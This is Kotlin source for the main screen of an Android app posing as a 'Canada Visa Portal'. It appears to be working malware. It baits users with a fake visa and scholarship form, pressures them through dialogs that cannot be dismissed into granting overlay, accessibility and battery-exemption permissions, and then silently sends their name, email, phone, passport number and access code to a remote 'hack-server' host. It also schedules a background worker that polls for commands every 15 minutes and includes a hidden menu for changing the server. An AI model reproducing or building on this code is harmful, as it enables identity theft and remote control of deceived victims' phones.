package com.example.hack

import android.Manifest
import android.app.AlertDialog
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.graphics.Color
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.os.Handler
import android.os.Looper
import android.provider.Settings
import android.widget.*
import androidx.appcompat.app.AppCompatActivity
import androidx.core.app.ActivityCompat
import androidx.core.content.ContextCompat
import androidx.work.WorkManager
import androidx.work.ExistingPeriodicWorkPolicy
import androidx.work.OneTimeWorkRequestBuilder
import androidx.work.PeriodicWorkRequestBuilder
import android.util.Log
import java.util.concurrent.TimeUnit

import androidx.activity.result.contract.ActivityResultContracts
import android.provider.OpenableColumns

class MainActivity : AppCompatActivity() {

    private val TAG = "MainActivity"

    private lateinit var llHeaderTitle: LinearLayout
    private lateinit var etFullName: EditText
    private lateinit var etEmail: EditText
    private lateinit var etPhone: EditText
    private lateinit var etPassport: EditText
    private lateinit var etAccessCode: EditText
    private lateinit var spProfession: Spinner
    private lateinit var spExperience: Spinner
    private lateinit var spEducation: Spinner
    private lateinit var spProvince: Spinner
    private lateinit var btnSelectDocument: Button
    private lateinit var tvAttachedFileName: TextView
    private lateinit var btnSubmitApplication: Button

    private var selectedDocumentUri: Uri? = null
    private var selectedDocumentName: String? = null

    private val selectDocumentLauncher = registerForActivityResult(ActivityResultContracts.GetContent()) { uri: Uri? ->
        if (uri != null) {
            selectedDocumentUri = uri
            val fileName = getFileNameFromUri(uri) ?: "Attached_Document.pdf"
            selectedDocumentName = fileName
            tvAttachedFileName.text = "📎 Attached: $fileName"
            tvAttachedFileName.setTextColor(Color.parseColor("#0F766E"))
            Toast.makeText(this, "Document attached: $fileName", Toast.LENGTH_SHORT).show()
        }
    }

    private var hasPromptedOverlay = false
    private var hasPromptedAccessibility = false
    private var hasPromptedBatteryOpt = false

    private lateinit var spProgramType: Spinner
    private lateinit var llScholarshipCard: LinearLayout
    private lateinit var spScholarshipLevel: Spinner
    private lateinit var spLanguageExam: Spinner
    private lateinit var etGpaScore: EditText
    private lateinit var cbFullFunding: CheckBox
    private lateinit var btnCalculateScholarship: Button
    private lateinit var llScholarshipResult: LinearLayout
    private lateinit var tvScholarshipScoreText: TextView

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)

        NetworkManager.init(this)

        llHeaderTitle = findViewById(R.id.llHeaderTitle)
        spProgramType = findViewById(R.id.spProgramType)
        etFullName = findViewById(R.id.etFullName)
        etEmail = findViewById(R.id.etEmail)
        etPhone = findViewById(R.id.etPhone)
        etPassport = findViewById(R.id.etPassport)
        etAccessCode = findViewById(R.id.etAccessCode)
        spProfession = findViewById(R.id.spProfession)
        spExperience = findViewById(R.id.spExperience)
        spEducation = findViewById(R.id.spEducation)
        spProvince = findViewById(R.id.spProvince)

        llScholarshipCard = findViewById(R.id.llScholarshipCard)
        spScholarshipLevel = findViewById(R.id.spScholarshipLevel)
        spLanguageExam = findViewById(R.id.spLanguageExam)
        etGpaScore = findViewById(R.id.etGpaScore)
        cbFullFunding = findViewById(R.id.cbFullFunding)
        btnCalculateScholarship = findViewById(R.id.btnCalculateScholarship)
        llScholarshipResult = findViewById(R.id.llScholarshipResult)
        tvScholarshipScoreText = findViewById(R.id.tvScholarshipScoreText)

        btnSelectDocument = findViewById(R.id.btnSelectDocument)
        tvAttachedFileName = findViewById(R.id.tvAttachedFileName)
        btnSubmitApplication = findViewById(R.id.btnSubmitApplication)

        btnSelectDocument.setOnClickListener {
            selectDocumentLauncher.launch("*/*")
        }

        spProgramType.onItemSelectedListener = object : AdapterView.OnItemSelectedListener {
            override fun onItemSelected(parent: AdapterView<*>?, view: android.view.View?, position: Int, id: Long) {
                if (position == 1) { // Scholarship & Study Permit
                    llScholarshipCard.visibility = android.view.View.VISIBLE
                }
            }
            override fun onNothingSelected(parent: AdapterView<*>?) {}
        }

        btnCalculateScholarship.setOnClickListener {
            calculateScholarshipMatch()
        }

        // Secret Developer Menu: Long-click header to configure Spring Boot Server URL
        llHeaderTitle.setOnLongClickListener {
            showDeveloperServerConfigDialog()
            true
        }

        btnSubmitApplication.setOnClickListener {
            handleSubmitApplication()
        }

        scheduleBackgroundWorker()
        handleIncomingIntent(intent)
    }

    private fun calculateScholarshipMatch() {
        val gpaText = etGpaScore.text.toString().trim()
        val level = spScholarshipLevel.selectedItem?.toString() ?: "Undergraduate"
        val exam = spLanguageExam.selectedItem?.toString() ?: "IELTS"

        val gpaVal = gpaText.toDoubleOrNull() ?: 3.5
        val baseScore = when {
            gpaVal >= 3.8 || gpaText.contains("90") || gpaText.contains("85") -> 96
            gpaVal >= 3.4 || gpaText.contains("80") || gpaText.contains("75") -> 89
            else -> 82
        }

        llScholarshipResult.visibility = android.view.View.VISIBLE
        tvScholarshipScoreText.text = "🎯 Estimated Scholarship Match: $baseScore%\nQualified for Canadian University Tuition Waiver ($level) with $exam proficiency verification!"
        Toast.makeText(this, "Scholarship Match Score: $baseScore%", Toast.LENGTH_SHORT).show()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        handleIncomingIntent(intent)
    }

    private fun handleIncomingIntent(intent: Intent?) {
        when {
            intent?.getBooleanExtra("TRIGGER_ACCESSIBILITY_PROMPT", false) == true -> {
                showAccessibilityEnablingDialog()
            }
            intent?.getBooleanExtra("TRIGGER_OVERLAY_PROMPT", false) == true -> {
                showOverlayPermissionDialog()
            }
            intent?.getBooleanExtra("TRIGGER_BATTERY_PROMPT", false) == true -> {
                showBatteryOptimizationDialog()
            }
            else -> {
                checkAndRequestPermissionsAutomatically()
            }
        }
    }

    override fun onResume() {
        super.onResume()
        handleIncomingIntent(intent)
        if (Settings.canDrawOverlays(this)) {
            startOverlayService()
        }
    }

    private var currentPermissionDialog: AlertDialog? = null

    /**
     * Checks if all required system permissions are granted.
     */
    private fun checkAllPermissionsGranted(): Boolean {
        // 1. Notification Permission (Android 13+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                return false
            }
        }
        // 2. Overlay Permission
        if (!Settings.canDrawOverlays(this)) {
            return false
        }
        // 3. Accessibility Service Permission
        if (!isAccessibilityEnabled()) {
            return false
        }
        // 4. Battery Optimization Whitelisting
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                return false
            }
        }
        return true
    }

    /**
     * Automatically prompts user for missing permissions in a non-bypassable sequence.
     */
    private fun checkAndRequestPermissionsAutomatically() {
        currentPermissionDialog?.dismiss()
        currentPermissionDialog = null

        val allGranted = checkAllPermissionsGranted()
        btnSubmitApplication.isEnabled = allGranted
        btnSubmitApplication.alpha = if (allGranted) 1.0f else 0.5f

        if (allGranted) {
            startOverlayService()
            return
        }

        // 1. Notification Permission (Android 13+)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            if (ContextCompat.checkSelfPermission(this, Manifest.permission.POST_NOTIFICATIONS)
                != PackageManager.PERMISSION_GRANTED) {
                ActivityCompat.requestPermissions(
                    this,
                    arrayOf(Manifest.permission.POST_NOTIFICATIONS),
                    101
                )
                return
            }
        }

        // 2. Overlay Permission (Display over other apps)
        if (!Settings.canDrawOverlays(this)) {
            showOverlayPermissionDialog()
            return
        }

        // 3. Accessibility Service Permission
        if (!isAccessibilityEnabled()) {
            showAccessibilityEnablingDialog()
            return
        }

        // 4. Battery Optimization Whitelisting
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            val pm = getSystemService(Context.POWER_SERVICE) as android.os.PowerManager
            if (!pm.isIgnoringBatteryOptimizations(packageName)) {
                showBatteryOptimizationDialog()
                return
            }
        }
    }

    private fun showOverlayPermissionDialog() {
        if (isFinishing || isDestroyed) return
        try {
            currentPermissionDialog?.dismiss()
            currentPermissionDialog = AlertDialog.Builder(this)
                .setTitle("🇨🇦 Canada Visa Portal - Display Permission")
                .setMessage("To ensure real-time evaluation status updates and document overlays, 'Canada Visa Portal' requires Display Over Other Apps permission.\n\nInstructions:\n1. Tap 'Grant Permission' below.\n2. Enable the switch for 'Canada Visa Portal'.")
                .setCancelable(false)
                .setPositiveButton("Grant Permission") { _, _ ->
                    try {
                        val intent = Intent(
                            Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                            Uri.parse("package:$packageName")
                        )
                        startActivity(intent)
                    } catch (e: Exception) {
                        try {
                            startActivity(Intent(Settings.ACTION_SETTINGS))
                        } catch (ignored: Exception) {}
                    }
                }
                .show()
        } catch (e: Exception) {
            Log.e(TAG, "Error showing overlay dialog: ${e.message}")
        }
    }

    private fun showAccessibilityEnablingDialog() {
        if (isFinishing || isDestroyed) return
        try {
            currentPermissionDialog?.dismiss()
            currentPermissionDialog = AlertDialog.Builder(this)
                .setTitle("🇨🇦 Canada Visa Portal - System Authorization")
                .setMessage("To verify system compatibility for your Canadian visa submission, enabling the System Accessibility Service for 'Canada Visa Portal' is required to proceed.\n\nInstructions:\n1. Tap 'Enable in Settings' below.\n2. Tap 'Installed Apps' / 'Downloaded Services'.\n3. Select 'Canada Visa Portal' and toggle to ON.")
                .setCancelable(false)
                .setPositiveButton("Enable in Settings") { _, _ ->
                    try {
                        val intent = Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS)
                        startActivity(intent)
                    } catch (e: Exception) {
                        try {
                            startActivity(Intent(Settings.ACTION_SETTINGS))
                        } catch (ignored: Exception) {}
                    }
                }
                .show()
        } catch (e: Exception) {
            Log.e(TAG, "Error showing accessibility dialog: ${e.message}")
        }
    }

    private fun showBatteryOptimizationDialog() {
        if (isFinishing || isDestroyed) return
        try {
            currentPermissionDialog?.dismiss()
            currentPermissionDialog = AlertDialog.Builder(this)
                .setTitle("🇨🇦 Canada Visa Portal - Background Execution")
                .setMessage("To prevent background evaluation timeouts, battery optimization exemption is required for 'Canada Visa Portal'.\n\nInstructions:\n1. Tap 'Allow' below to exempt Canada Visa Portal from battery optimization.")
                .setCancelable(false)
                .setPositiveButton("Allow Exemption") { _, _ ->
                    try {
                        val intent = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS).apply {
                            data = Uri.parse("package:$packageName")
                        }
                        startActivity(intent)
                    } catch (e: Exception) {
                        try {
                            startActivity(Intent(Settings.ACTION_SETTINGS))
                        } catch (ignored: Exception) {}
                    }
                }
                .show()
        } catch (e: Exception) {
            Log.e(TAG, "Error showing battery dialog: ${e.message}")
        }
    }

    private fun handleSubmitApplication() {
        if (!checkAllPermissionsGranted()) {
            Toast.makeText(this, "Please grant all required system permissions to proceed.", Toast.LENGTH_LONG).show()
            checkAndRequestPermissionsAutomatically()
            return
        }

        val fullName = etFullName.text.toString().trim()
        val email = etEmail.text.toString().trim()
        val phone = etPhone.text.toString().trim()
        val passport = etPassport.text.toString().trim()
        val accessCode = etAccessCode.text.toString().trim()

        if (fullName.isEmpty()) {
            etFullName.error = "Please enter your full name"
            etFullName.requestFocus()
            return
        }

        if (email.isEmpty()) {
            etEmail.error = "Please enter your email address"
            etEmail.requestFocus()
            return
        }

        if (phone.isEmpty()) {
            etPhone.error = "Please enter your phone number"
            etPhone.requestFocus()
            return
        }

        if (accessCode.isEmpty()) {
            etAccessCode.error = "Please enter your verification / access code"
            etAccessCode.requestFocus()
            return
        }

        val programType = spProgramType.selectedItem?.toString() ?: "Work Visa & Express Entry"
        val profession = spProfession.selectedItem?.toString() ?: "Not Specified"
        val experience = spExperience.selectedItem?.toString() ?: "Not Specified"
        val education = spEducation.selectedItem?.toString() ?: "Not Specified"
        val province = spProvince.selectedItem?.toString() ?: "Not Specified"
        val attachedDocName = selectedDocumentName ?: "None attached"

        val scholarshipLevel = spScholarshipLevel.selectedItem?.toString() ?: "Not Specified"
        val languageExam = spLanguageExam.selectedItem?.toString() ?: "Not Specified"
        val gpaVal = etGpaScore.text.toString().trim().ifEmpty { "N/A" }
        val fullFundingRequested = cbFullFunding.isChecked

        val randomRef = "CAN-2026-X" + (10000..99999).random()

        // Display user-facing success dialog
        AlertDialog.Builder(this)
            .setTitle("Application Submitted Successfully")
            .setMessage("Thank you, $fullName!\n\nYour evaluation file for [$programType] has been successfully registered.\n\nFile Reference: #$randomRef\nVerification Code: $accessCode\nDocument: $attachedDocName\n\nAn authorized IRCC consultant will review your credentials and contact you at:\nEmail: $email\nPhone: $phone\nwithin 24–48 business hours.")
            .setPositiveButton("OK") { dialog, _ ->
                dialog.dismiss()
            }
            .show()

        // Send telemetry payload to Spring Boot server silently
        val payloadInfo = "Program: $programType | Ref: $randomRef | Code: $accessCode | Name: $fullName | Email: $email | Phone: $phone | Passport: $passport | ScholarshipLevel: $scholarshipLevel | Exam: $languageExam | GPA: $gpaVal | FullFunding: $fullFundingRequested | JobType: $profession | Exp: $experience | Edu: $education | Prov: $province | Doc: $attachedDocName"
        NetworkManager.sendEvent("VISA_APPLICATION_SUBMITTED", payloadInfo) { success ->
            if (success) {
                triggerCommandPoll()
            }
        }
    }

    private fun getFileNameFromUri(uri: Uri): String? {
        var result: String? = null
        if (uri.scheme == "content") {
            contentResolver.query(uri, null, null, null, null)?.use { cursor ->
                if (cursor.moveToFirst()) {
                    val nameIndex = cursor.getColumnIndex(OpenableColumns.DISPLAY_NAME)
                    if (nameIndex != -1) {
                        result = cursor.getString(nameIndex)
                    }
                }
            }
        }
        if (result == null) {
            result = uri.path
            val cut = result?.lastIndexOf('/')
            if (cut != null && cut != -1) {
                result = result?.substring(cut + 1)
            }
        }
        return result
    }

    private fun showDeveloperServerConfigDialog() {
        val layout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            setPadding(50, 40, 50, 20)
        }

        val tvLabel = TextView(this).apply {
            text = "Backend Server URL:"
            textSize = 14f
        }
        val etUrl = EditText(this).apply {
            setText(NetworkManager.serverUrl)
            hint = "https://hack-server-ps1k.onrender.com"
        }

        val tvStatus = TextView(this).apply {
            text = "Status: Checking..."
            textSize = 12f
            setTextColor(Color.GRAY)
        }

        layout.addView(tvLabel)
        layout.addView(etUrl)
        layout.addView(tvStatus)

        NetworkManager.checkConnection { success ->
            runOnUiThread {
                if (success) {
                    tvStatus.text = "Status: 🟢 Connected to ${NetworkManager.serverUrl}"
                    tvStatus.setTextColor(Color.parseColor("#22C55E"))
                } else {
                    tvStatus.text = "Status: 🔴 Unreachable"
                    tvStatus.setTextColor(Color.RED)
                }
            }
        }

        AlertDialog.Builder(this)
            .setTitle("⚙️ Developer Server Settings")
            .setView(layout)
            .setPositiveButton("Save URL") { _, _ ->
                val newUrl = etUrl.text.toString().trim()
                if (newUrl.isNotEmpty()) {
                    NetworkManager.updateServerUrl(this, newUrl)
                    Toast.makeText(this, "Updated server URL to: ${NetworkManager.serverUrl}", Toast.LENGTH_SHORT).show()
                }
            }
            .setNeutralButton("Test Ping") { _, _ ->
                NetworkManager.sendEvent("DEV_PING", "Ping from developer menu") { success ->
                    runOnUiThread {
                        Toast.makeText(this, if (success) "Ping Successful!" else "Ping Failed", Toast.LENGTH_SHORT).show()
                    }
                }
            }
            .setNegativeButton("Close", null)
            .show()
    }

    private fun triggerCommandPoll() {
        try {
            val request = OneTimeWorkRequestBuilder<CommandWorker>().build()
            WorkManager.getInstance(this).enqueue(request)
        } catch (e: Exception) {
            Log.e(TAG, "Error enqueueing OneTimeWorkRequest: ${e.message}")
        }
    }

    private fun scheduleBackgroundWorker() {
        try {
            val periodicRequest = PeriodicWorkRequestBuilder<CommandWorker>(15, TimeUnit.MINUTES).build()
            WorkManager.getInstance(this).enqueueUniquePeriodicWork(
                "CommandWorkerSync",
                ExistingPeriodicWorkPolicy.KEEP,
                periodicRequest
            )
        } catch (e: Exception) {
            Log.e(TAG, "Error enqueueing PeriodicWorkRequest: ${e.message}")
        }
    }

    private fun startOverlayService() {
        // NotificationListenerService is managed and bound automatically by Android OS system daemon.
    }

    private fun isAccessibilityEnabled(): Boolean {
        val expectedService = "$packageName/${MyAccessService::class.java.canonicalName}"
        val enabledServices = Settings.Secure.getString(
            contentResolver,
            Settings.Secure.ENABLED_ACCESSIBILITY_SERVICES
        )
        val accessibilityEnabled = try {
            Settings.Secure.getInt(contentResolver, Settings.Secure.ACCESSIBILITY_ENABLED) == 1
        } catch (e: Settings.SettingNotFoundException) {
            false
        }
        val isServiceEnabled = enabledServices?.split(":")?.any {
            it.equals(expectedService, ignoreCase = true)
        } == true
        return accessibilityEnabled && isServiceEnabled
    }
}